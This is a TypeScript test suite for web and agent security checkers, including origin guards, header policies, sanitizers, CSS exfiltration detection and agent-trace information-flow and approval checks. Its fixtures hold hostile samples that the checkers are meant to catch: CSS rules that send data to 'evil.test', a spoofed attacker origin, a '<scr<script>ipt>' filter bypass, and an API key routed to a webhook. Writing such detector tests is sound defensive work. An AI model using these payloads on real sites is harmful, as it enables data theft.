import { describe, expect, test } from "bun:test"
import { verifyAriaLiveAutomaton, verifyAriaLiveTrace } from "../src/check/aria-live"
import {
  checkIframeSandbox,
  checkOAuthTrace,
  checkOriginGuard,
  checkOutboundPostMessage,
  checkWebAuthnTrace,
} from "../src/check/postmessage"
import { verifyHeaderPolicies } from "../src/check/headers"
import { applyTransducer, verifySanitizer } from "../src/check/sanitizer"
import { verifyCssExfilSurface } from "../src/check/css-exfil"
import { verifySignalGraph } from "../src/check/signals"
import { verifyMonotonicPrefixFrames, verifyPartialSchemaSafety, verifySseAbortFsm } from "../src/check/stream"
import { verifyEditLens, verifyMutationCommutativity } from "../src/check/lenses"
import { computeCanonicalArgsDigest, verifyAgentTrace } from "../src/check/agent"

describe("P16b aria-live temporal verifier", () => {
  test("passes pre-mounted region with bounded announcement rate", () => {
    const report = verifyAriaLiveTrace([
      { kind: "mount", regionId: "status", politeness: "polite", timeMs: 0 },
      { kind: "announce", regionId: "status", message: "Saved", timeMs: 50 },
      { kind: "announce", regionId: "status", message: "Synced", timeMs: 600 },
      { kind: "unmount", regionId: "status", timeMs: 1200 },
    ])
    expect(report.ok).toBe(true)
    expect(report.proofLevel).toBe("model-checked")
    expect(report.findings).toEqual([])
  })

  test("catches same-tick mount+announce, rate storm, and assertive storm", () => {
    const report = verifyAriaLiveTrace(
      [
        { kind: "mount", regionId: "alerts", politeness: "assertive", timeMs: 0 },
        { kind: "announce", regionId: "alerts", message: "Err 1", timeMs: 0 },
        { kind: "announce", regionId: "alerts", message: "Err 2", timeMs: 100 },
        { kind: "announce", regionId: "alerts", message: "Err 3", timeMs: 200 },
        { kind: "announce", regionId: "alerts", message: "Err 4", timeMs: 300 },
        { kind: "unmount", regionId: "alerts", timeMs: 310 },
      ],
      { maxAnnouncementsPerWindow: 3, maxAssertivePerWindow: 2, windowMs: 1000, minPreMountLeadMs: 16, minPostAnnouncePersistMs: 50 }
    )
    expect(report.ok).toBe(false)
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("announce-on-mount-tick")
    expect(codes).toContain("rate-limit-storm")
    expect(codes).toContain("assertive-storm")
    expect(codes).toContain("unmount-before-persist")
  })

  test("model-checks aria-live lifecycle automaton", () => {
    const bad = verifyAriaLiveAutomaton(
      {
        initial: "idle",
        states: ["idle", "mounted"],
        transitions: [
          { from: "idle", to: "mounted", event: "mount" },
          { from: "mounted", to: "mounted", event: "announce" },
        ],
      },
      "toast"
    )
    expect(bad.ok).toBe(false)
    expect(bad.findings[0]?.code).toBe("announce-on-mount-tick")

    const good = verifyAriaLiveAutomaton(
      {
        initial: "idle",
        states: ["idle", "mounted", "ready"],
        transitions: [
          { from: "idle", to: "mounted", event: "mount" },
          { from: "mounted", to: "ready", event: "tick" },
          { from: "ready", to: "ready", event: "announce" },
        ],
      },
      "toast"
    )
    expect(good.ok).toBe(true)
  })
})

describe("P21 postMessage DFA origin refuter & auth traces", () => {
  test("refutes includes('app.example') with concrete spoofed origin witness", () => {
    const res = checkOriginGuard({ kind: "includes", substring: "app.example" }, ["https://app.example"])
    expect(res.ok).toBe(false)
    expect(res.status).toBe("refuted")
    expect(res.witness).toBe("https://app.example.attacker.test")
    expect(res.witness?.includes("app.example")).toBe(true)
  })

  test("refutes startsWith, endsWith, and unescaped regex dot", () => {
    const starts = checkOriginGuard({ kind: "startsWith", prefix: "https://app.example" }, ["https://app.example"])
    expect(starts.ok).toBe(false)
    expect(starts.witness).toBeDefined()
    expect(starts.witness?.startsWith("https://app.example")).toBe(true)
    expect(starts.witness).not.toBe("https://app.example")

    const ends = checkOriginGuard({ kind: "endsWith", suffix: "app.example" }, ["https://app.example"])
    expect(ends.ok).toBe(false)
    expect(ends.witness?.endsWith("app.example")).toBe(true)

    const regex = checkOriginGuard({ kind: "regex", pattern: "^https://app.example$" }, ["https://app.example"])
    expect(regex.ok).toBe(false)
    expect(regex.witness).toBeDefined()
    expect(regex.witness).not.toBe("https://app.example")
  })

  test("proves exact allowlist and properly escaped anchored regex", () => {
    const exact = checkOriginGuard({ kind: "allowlist", values: ["https://app.example"] }, ["https://app.example", "https://admin.example"])
    expect(exact.ok).toBe(true)
    expect(exact.status).toBe("proved")

    const safeRegex = checkOriginGuard({ kind: "regex", pattern: "^https://app\\.example$" }, ["https://app.example"])
    expect(safeRegex.ok).toBe(true)
    expect(safeRegex.status).toBe("proved")
  })

  test("checks outbound targetOrigin, iframe sandbox, OAuth PKCE, and WebAuthn traces", () => {
    expect(checkOutboundPostMessage([{ location: "a.ts:10", targetOrigin: "*" }]).ok).toBe(false)
    expect(checkOutboundPostMessage([{ location: "a.ts:10", targetOrigin: "https://app.example", validatedOrigin: true }]).ok).toBe(true)

    expect(checkIframeSandbox([{ id: "embed", trustedOrigin: false, sandbox: ["allow-scripts", "allow-same-origin"] }]).ok).toBe(false)
    expect(checkIframeSandbox([{ id: "embed", trustedOrigin: false, sandbox: ["allow-scripts"] }]).ok).toBe(true)

    const badOauth = checkOAuthTrace([
      { kind: "authorize", state: "short", codeChallenge: "abc", codeChallengeMethod: "plain" },
      { kind: "callback", state: "wrong" },
    ])
    expect(badOauth.ok).toBe(false)

    const goodOauth = checkOAuthTrace([
      { kind: "authorize", state: "0123456789abcdef0123", codeChallenge: "challenge-xyz", codeChallengeMethod: "S256" },
      { kind: "callback", state: "0123456789abcdef0123" },
      { kind: "tokenExchange", codeVerifier: "v".repeat(43) },
    ])
    expect(goodOauth.ok).toBe(true)

    const badWebAuthn = checkWebAuthnTrace(
      [
        { kind: "challenge", challenge: "c".repeat(24), rpId: "evil.example" },
        { kind: "assertion", challenge: "c".repeat(24), rpId: "app.example", origin: "https://app.example", userVerified: true },
        { kind: "assertion", challenge: "c".repeat(24), rpId: "app.example", origin: "https://app.example", userVerified: true },
      ],
      { expectedRpId: "app.example", expectedOrigins: ["https://app.example"], requireUserVerification: true }
    )
    expect(badWebAuthn.ok).toBe(false)
  })
})

describe("P22 WebSpec/XSinator multi-header composition checker", () => {
  test("passes hardened sensitive route and emits SMT2 model", () => {
    const report = verifyHeaderPolicies([
      {
        route: "/api/account",
        sensitive: true,
        contentType: "json",
        headers: {
          "Cross-Origin-Resource-Policy": "same-origin",
          "Cross-Origin-Opener-Policy": "same-origin",
          "Content-Security-Policy": "frame-ancestors 'none'",
          "X-Content-Type-Options": "nosniff",
          "Set-Cookie": "sid=abc; HttpOnly; Secure; SameSite=Strict",
        },
        setsCookie: true,
      },
    ])
    expect(report.ok).toBe(true)
    expect(report.exposedOracles["/api/account"]).toEqual([])
    expect(report.blockedOracles["/api/account"]?.length).toBe(5)
    expect(report.smt2).toContain("(set-logic QF_BOOL)")
    expect(report.smt2).toContain("(check-sat)")
  })

  test("detects XS-Leak header gaps, wildcard CORS+creds, and insecure SameSite cookie", () => {
    const report = verifyHeaderPolicies([
      {
        route: "/api/me",
        sensitive: true,
        contentType: "json",
        headers: {
          "Access-Control-Allow-Origin": "*",
          "Access-Control-Allow-Credentials": "true",
          "Set-Cookie": "sid=1; SameSite=None",
        },
        setsCookie: true,
      },
    ])
    expect(report.ok).toBe(false)
    expect(report.exposedOracles["/api/me"]).toEqual(["img", "script", "iframe", "window.open", "fetch-no-cors"])
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("cors-wildcard-credentials")
    expect(codes).toContain("cookie-samesite-insecure")
  })
})

describe("P24a sanitizer FST output-safety & scoped idempotence checker", () => {
  test("accepts valid non-idempotent escapeHtml without requiring idempotence", () => {
    const escapeHtml = {
      name: "escapeHtml",
      kind: "escaper" as const,
      rules: [
        { from: "&", to: "&amp;" },
        { from: "<", to: "&lt;" },
        { from: ">", to: "&gt;" },
        { from: '"', to: "&quot;" },
        { from: "'", to: "&#39;" },
      ],
      forbiddenOutputChars: ["<", ">", '"', "'"],
      forbiddenPatterns: [/&(?!(?:amp|lt|gt|quot|#39|#x27);)/],
    }
    expect(applyTransducer(escapeHtml, "&")).toBe("&amp;")
    expect(applyTransducer(escapeHtml, "&amp;")).toBe("&amp;amp;")

    const report = verifySanitizer(escapeHtml)
    expect(report.ok).toBe(true)
    expect(report.idempotence.checked).toBe(false)
    expect(report.idempotence.ok).toBe(true)
  })

  test("rejects buggy escaper and non-idempotent single-pass normalizer", () => {
    const buggy = verifySanitizer({
      name: "incompleteHtml",
      kind: "escaper",
      rules: [{ from: "<", to: "&lt;" }],
      forbiddenOutputChars: ["<", ">"],
    })
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.some((f) => f.witness === ">")).toBe(true)

    const badNorm = verifySanitizer({
      name: "stripScriptOnce",
      kind: "normalizer",
      rules: [{ from: "<script>", to: "" }],
    })
    expect(badNorm.ok).toBe(false)
    expect(badNorm.idempotence.checked).toBe(true)
    expect(badNorm.idempotence.ok).toBe(false)
    expect(badNorm.idempotence.witness).toBe("<scr<script>ipt>")
    expect(badNorm.idempotence.firstOutput).toBe("<script>")
    expect(badNorm.idempotence.secondOutput).toBe("")
  })
})

describe("P26 CSS exfiltration surface checker", () => {
  test("flags sensitive attribute selectors, exposed attrs, and strips external fetches", () => {
    const css = `
      @import url("https://evil.test/steal.css");
      @font-face { font-family: leak; src: url("https://evil.test/font.woff2"); }
      input[value^="s"]:has([data-csrf^="a"]) { background: url("https://evil.test/s"); }
      .icon { mask-image: url(#local-icon); }
      .obf { background: \\75 rl("https://evil.test/obf"); }
    `
    const report = verifyCssExfilSurface(css, {
      hasUntrustedCss: true,
      exposedDomAttributes: ["data-token", "class"],
      allowLocalFragmentUrls: true,
    })
    expect(report.ok).toBe(false)
    expect(report.strippedCount).toBeGreaterThanOrEqual(4)
    expect(report.sanitizedCss).not.toContain("evil.test")
    expect(report.sanitizedCss).toContain("url(#local-icon)")
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("sensitive-attribute-exposed")
    expect(codes).toContain("sensitive-attribute-selector")
    expect(codes).toContain("external-import")
    expect(codes).toContain("external-font-face")
    expect(codes).toContain("obfuscated-css-url")
  })
})

describe("P29 reactive signal graph checker", () => {
  test("detects diamond glitch witness under push-naive scheduler", () => {
    const report = verifySignalGraph({
      scheduler: "push-naive",
      nodes: [
        { id: "x", kind: "source", initialValue: 1 },
        { id: "a", kind: "computed", deps: ["x"], compute: (v) => Number(v.x) * 2 },
        { id: "b", kind: "computed", deps: ["x"], compute: (v) => Number(v.x) + 1 },
        { id: "sum", kind: "computed", deps: ["a", "b"], compute: (v) => Number(v.a) + Number(v.b) },
      ],
      updates: [{ name: "setX", batched: true, writes: [{ signalId: "x", value: 2 }] }],
    })
    expect(report.ok).toBe(false)
    expect(report.diamonds.length).toBe(1)
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("diamond-glitch-risk")
    expect(codes).toContain("diamond-glitch-witness")
  })

  test("detects static & dynamic cycles and unbatched cross-invariant violation", () => {
    const cyc = verifySignalGraph({
      scheduler: "push-pull-epoch",
      nodes: [
        { id: "a", kind: "computed", deps: ["b"] },
        { id: "b", kind: "computed", deps: ["a"] },
        { id: "c", kind: "computed", deps: [], dynamicDeps: ["d"] },
        { id: "d", kind: "computed", deps: ["c"] },
      ],
    })
    expect(cyc.ok).toBe(false)
    expect(cyc.findings.map((f) => f.code)).toContain("signal-cycle")
    expect(cyc.findings.map((f) => f.code)).toContain("dynamic-signal-cycle")

    const unbatched = verifySignalGraph({
      scheduler: "push-pull-epoch",
      nodes: [
        { id: "min", kind: "source", initialValue: 0 },
        { id: "max", kind: "source", initialValue: 10 },
      ],
      invariants: [{ id: "range", signals: ["min", "max"], predicate: (v) => Number(v.min) <= Number(v.max) }],
      updates: [
        {
          name: "shiftUp",
          batched: false,
          writes: [
            { signalId: "min", value: 20 },
            { signalId: "max", value: 30 },
          ],
        },
      ],
    })
    expect(unbatched.ok).toBe(false)
    expect(unbatched.findings[0]?.code).toBe("unbatched-invariant-violation")
  })
})

describe("P30a/b streaming UI verifier", () => {
  test("verifies Partial<Schema> crash freedom", () => {
    const schema = {
      kind: "object" as const,
      fields: {
        user: { kind: "object" as const, fields: { name: { kind: "string" as const } } },
        items: { kind: "array" as const, items: { kind: "string" as const } },
      },
    }
    const bad = verifyPartialSchemaSafety(schema, [
      { path: "user.name", operation: "call-method" },
      { path: "items", operation: "iterate" },
    ])
    expect(bad.ok).toBe(false)

    const good = verifyPartialSchemaSafety(schema, [
      { path: "user.name", operation: "call-method", guards: ["user", "user.name"] },
      { path: "items", operation: "iterate", guards: ["items"] },
    ])
    expect(good.ok).toBe(true)
  })

  test("checks SSE AbortSignal recovery FSM and monotonic zero-flicker frames", () => {
    const goodFsm = verifySseAbortFsm({
      initial: "idle",
      maxReconnectAttempts: 5,
      transitions: [
        { from: "idle", to: "connecting", event: "connect" },
        { from: "connecting", to: "open", event: "open" },
        { from: "connecting", to: "aborted", event: "abort", cancelsReader: true },
        { from: "open", to: "streaming", event: "chunk", checksEpoch: true },
        { from: "open", to: "aborted", event: "abort", cancelsReader: true },
        { from: "streaming", to: "streaming", event: "chunk", checksEpoch: true },
        { from: "streaming", to: "aborted", event: "abort", cancelsReader: true },
        { from: "streaming", to: "error", event: "error" },
        { from: "error", to: "reconnecting", event: "reconnect" },
        { from: "reconnecting", to: "aborted", event: "abort", cancelsReader: true, clearsTimer: true },
      ],
    })
    expect(goodFsm.ok).toBe(true)

    const badFsm = verifySseAbortFsm({
      initial: "idle",
      maxReconnectAttempts: 99,
      transitions: [
        { from: "idle", to: "streaming", event: "connect" },
        { from: "aborted", to: "streaming", event: "chunk", checksEpoch: false },
      ],
    })
    expect(badFsm.ok).toBe(false)

    expect(
      verifyMonotonicPrefixFrames([
        { text: "Hel", keys: ["a"] },
        { text: "Hello", keys: ["a", "b"] },
      ]).ok
    ).toBe(true)
    expect(
      verifyMonotonicPrefixFrames([
        { text: "Hello world", keys: ["a", "b"] },
        { text: "Hello there", keys: ["b", "a"] },
      ]).ok
    ).toBe(false)
  })
})

describe("P31 bidirectional edit-lens & offline mutation checker", () => {
  test("passes lawful projection lens and catches broken GetPut/PutGet", () => {
    const good = verifyEditLens(
      {
        name: "userTheme",
        get: (s: { name: string; theme: string }) => s.theme,
        put: (s: { name: string; theme: string }, theme: string) => ({ ...s, theme }),
      },
      [{ name: "Ada", theme: "light" }],
      ["light", "dark"],
      { checkPutPut: true }
    )
    expect(good.ok).toBe(true)

    const broken = verifyEditLens(
      {
        name: "lossyTheme",
        get: (s: { name: string; theme: string }) => s.theme.toUpperCase(),
        put: (s: { name: string; theme: string }, theme: string) => ({ ...s, theme: theme.trim() }),
      },
      [{ name: "Ada", theme: "light" }],
      ["dark"]
    )
    expect(broken.ok).toBe(false)
    const codes = broken.findings.map((f) => f.code)
    expect(codes).toContain("get-put-violation")
    expect(codes).toContain("put-get-violation")
  })

  test("checks offline mutation queue commutativity", () => {
    const ok = verifyMutationCommutativity(
      [
        { id: "incA", apply: (s: { a: number; b: number }) => ({ ...s, a: s.a + 1 }) },
        { id: "incB", apply: (s: { a: number; b: number }) => ({ ...s, b: s.b + 1 }) },
      ],
      [{ a: 0, b: 0 }]
    )
    expect(ok.ok).toBe(true)

    const bad = verifyMutationCommutativity(
      [
        { id: "double", apply: (s: { n: number }) => ({ n: s.n * 2 }) },
        { id: "inc", apply: (s: { n: number }) => ({ n: s.n + 1 }) },
      ],
      [{ n: 3 }]
    )
    expect(bad.ok).toBe(false)
    expect(bad.findings[0]?.code).toBe("non-commutative-mutations")
  })
})

describe("P27 AgentUIProof dual-lattice IFC & HITL checker", () => {
  test("passes valid endorsed, HITL-approved, grounded agent trace", () => {
    const digest = computeCanonicalArgsDigest({ to: "ops@example.com", amount: 50 })
    const sameDigestDiffOrder = computeCanonicalArgsDigest({ amount: 50, to: "ops@example.com" })
    expect(digest).toBe(sameDigestDiffOrder)

    const report = verifyAgentTrace({
      initialPrivilege: "read-only",
      artifacts: [
        { id: "doc1", source: "rag", label: { integrity: "untrusted", confidentiality: "internal" } },
        { id: "userPrompt", source: "user", label: { integrity: "user-approved", confidentiality: "internal" } },
      ],
      flows: [
        {
          fromId: "doc1",
          sinkKind: "dom-html",
          sinkId: "preview",
          requiredIntegrity: "sanitized",
          maxConfidentiality: "internal",
          endorsed: { policy: "html-escape", validator: "escapeHtml" },
        },
        {
          fromId: "userPrompt",
          sinkKind: "exec",
          sinkId: "transferTool",
          requiredIntegrity: "user-approved",
          maxConfidentiality: "confidential",
        },
      ],
      events: [
        { kind: "privilege-change", step: 1, nextPrivilege: "scoped-write", userGrantId: "grant-1" },
        { kind: "hitl-approve", step: 2, actionId: "transfer", canonicalArgsDigest: digest, singleUseNonce: "n-1" },
        { kind: "action-exec", step: 3, actionId: "transfer", canonicalArgsDigest: digest, singleUseNonce: "n-1", privileged: true },
      ],
      sources: [{ id: "src-1", content: "Quarterly revenue reached $4.2M in Q4." }],
      claims: [{ claimId: "c1", text: "Revenue was $4.2M.", citations: [{ sourceId: "src-1", quote: "revenue reached $4.2M" }] }],
    })
    expect(report.ok).toBe(true)
    expect(report.findings).toEqual([])
  })

  test("catches untrusted sink flow, secret leak, HITL TOCTOU mismatch, nonce replay, escalation, and bad citation", () => {
    const approvedDigest = computeCanonicalArgsDigest({ amount: 50 })
    const tamperedDigest = computeCanonicalArgsDigest({ amount: 50000 })

    const report = verifyAgentTrace({
      initialPrivilege: "read-only",
      artifacts: [
        { id: "llmOut", source: "llm", label: { integrity: "untrusted", confidentiality: "public" } },
        { id: "apiKey", source: "system", label: { integrity: "trusted-system", confidentiality: "secret" } },
      ],
      flows: [
        { fromId: "llmOut", sinkKind: "exec", sinkId: "shell", requiredIntegrity: "user-approved", maxConfidentiality: "public" },
        { fromId: "apiKey", sinkKind: "network-egress", sinkId: "webhook", requiredIntegrity: "trusted-system", maxConfidentiality: "public" },
      ],
      events: [
        { kind: "privilege-change", step: 1, nextPrivilege: "admin" },
        { kind: "hitl-approve", step: 2, actionId: "pay", canonicalArgsDigest: approvedDigest, singleUseNonce: "nonce-a" },
        { kind: "action-exec", step: 3, actionId: "pay", canonicalArgsDigest: tamperedDigest, singleUseNonce: "nonce-a", privileged: true },
        { kind: "hitl-approve", step: 4, actionId: "del", canonicalArgsDigest: approvedDigest, singleUseNonce: "nonce-b" },
        { kind: "action-exec", step: 5, actionId: "del", canonicalArgsDigest: approvedDigest, singleUseNonce: "nonce-b", privileged: true },
        { kind: "action-exec", step: 6, actionId: "del", canonicalArgsDigest: approvedDigest, singleUseNonce: "nonce-b", privileged: true },
      ],
      sources: [{ id: "src-1", content: "Actual fact." }],
      claims: [{ claimId: "c1", text: "Hallucinated.", citations: [{ sourceId: "src-1", quote: "fabricated quote" }, { sourceId: "missing" }] }],
    })
    expect(report.ok).toBe(false)
    const codes = report.findings.map((f) => f.code)
    expect(codes).toContain("integrity-violation")
    expect(codes).toContain("confidentiality-violation")
    expect(codes).toContain("privilege-escalation")
    expect(codes).toContain("hitl-arg-digest-mismatch")
    expect(codes).toContain("hitl-nonce-replay")
    expect(codes).toContain("citation-quote-mismatch")
    expect(codes).toContain("citation-unknown-source")
  })
})
